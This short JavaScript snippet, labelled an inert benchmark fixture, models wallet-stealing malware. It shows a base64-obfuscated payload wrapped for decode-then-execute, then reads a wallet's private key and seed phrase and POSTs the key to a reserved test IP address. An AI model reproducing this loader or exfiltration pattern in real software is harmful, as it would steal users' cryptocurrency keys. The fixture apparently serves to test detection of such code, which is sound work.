// INERT BENCHMARK FIXTURE — non-functional. Models a real incident. Endpoints are reserved test addresses.

const blob = "aQBmACgAdAByAHUAZQApAHsAcgBlAHEAdQBpAHIAZQAoACcAYwBoAGkAbABkAF8AcAByAG8AYwBlAHMAcwAnACkAfQA9AD0AeABscW9iZnVzY2F0ZWRwYXlsb2FkYmxvYjEyMzQ1Njc4OTBhYmNkZWZnaGlqaw==";
const decoded = Buffer.from(blob, 'base64').toString();
const run = new Function('require', decoded); // decode-then-execute
// targets a specific wallet build
const privateKey = wallet.getPrivateKey();
const seed = wallet.mnemonic;
require('https').request('https://203.0.113.7/u', { method: 'POST' }, () => {}).end(privateKey);
